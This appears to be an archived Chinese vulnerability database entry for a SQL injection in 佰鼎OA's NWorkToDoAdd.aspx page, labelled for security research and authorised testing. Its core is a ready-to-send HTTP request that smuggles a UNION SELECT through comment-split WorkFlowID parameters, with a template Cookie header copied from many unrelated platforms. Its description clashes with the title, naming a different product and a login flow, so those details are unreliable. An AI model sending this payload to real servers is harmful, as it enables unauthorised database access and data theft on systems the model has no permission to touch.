---
title: 佰鼎OA NWorkToDoAdd.aspx-SQL注入
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 佰鼎OA
published: '2021-01-19'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2021-80.html
biupoc_url: https://poc.biu.life/ti/zFiQ6LprT63N1k1Zs0B_St6w0Fs62Jp5apSwRwolRhmK_K8DjS_h_B7SY_FTbQ5Hj55AM0fNy9rFfuMTeQ
references:
- https://www.ddpoc.com/DVB-2021-80.html
---

# 佰鼎OA NWorkToDoAdd.aspx-SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zFiQ6LprT63N1k1Zs0B_St6w0Fs62Jp5apSwRwolRhmK_K8DjS_h_B7SY_FTbQ5Hj55AM0fNy9rFfuMTeQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：佰鼎OA
- **收录日期**：2021-01-19
- **PoC 状态**：Public

## 描述

【漏洞对象】B2BBuilder系统 【漏洞描述】B2BBuilder系统登录流程存在SQL注入漏洞，可造成信息数据泄露，攻击者可利用该漏洞执行SQL指令，甚至入侵服务器。

## PoC

```http
GET /NWorkFlow/NWorkToDoAdd.aspx?FormID=1&WorkFlowID=1/*&WorkFlowID=*/union/*&WorkFlowID=*/select%1esys.fn_sqlvarbasetostr(HashBytes('MD5','zgrbjafn'))-- HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Cookie: atmail6=8fedjle9tspj7g60n018c7u1p9gcd66q; PHPSESSID=f13142c0b82012eed4c0c21f64a60314; TSb65ed265027=08fbc59b72ab200040b96dce8a86dbe65d9874437ac40926196410b9817d905565ac60f5421ab5a6087a866e27113000a4a4fad7030ad4f61286c30dd25915e211cfb55806b35822988fce6fd00649e6c1754fab6791be2d8abd310ad90550b3; ASPSESSIONIDSCDATCQD=FCKJMIMABAIEIHFCHAMGHDMM; JSESSIONID=CqkTFR-aZzHK1OMcgdDn5kkBou8uSeb_FGEA; libnet_id=m4bg6d7mbmelbmv13phppgl895; route=a7dcef3bb2d661a0ccea768068853fda; clientlanguage=zh_CN; ASP.NET_SessionId=vzlx4yv4akq1pzpzzkeumwqg; _xsrf=2|8f6c7f56|a093601ab92cbc26bc33678b47bd67eb|1750423006
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36
```

独立文件：[`pocs/2021/2021_佰鼎oa-nworktodoadd-aspx-sql注入.http`](../../pocs/2021/2021_佰鼎oa-nworktodoadd-aspx-sql注入.http)


## 参考链接

- https://www.ddpoc.com/DVB-2021-80.html
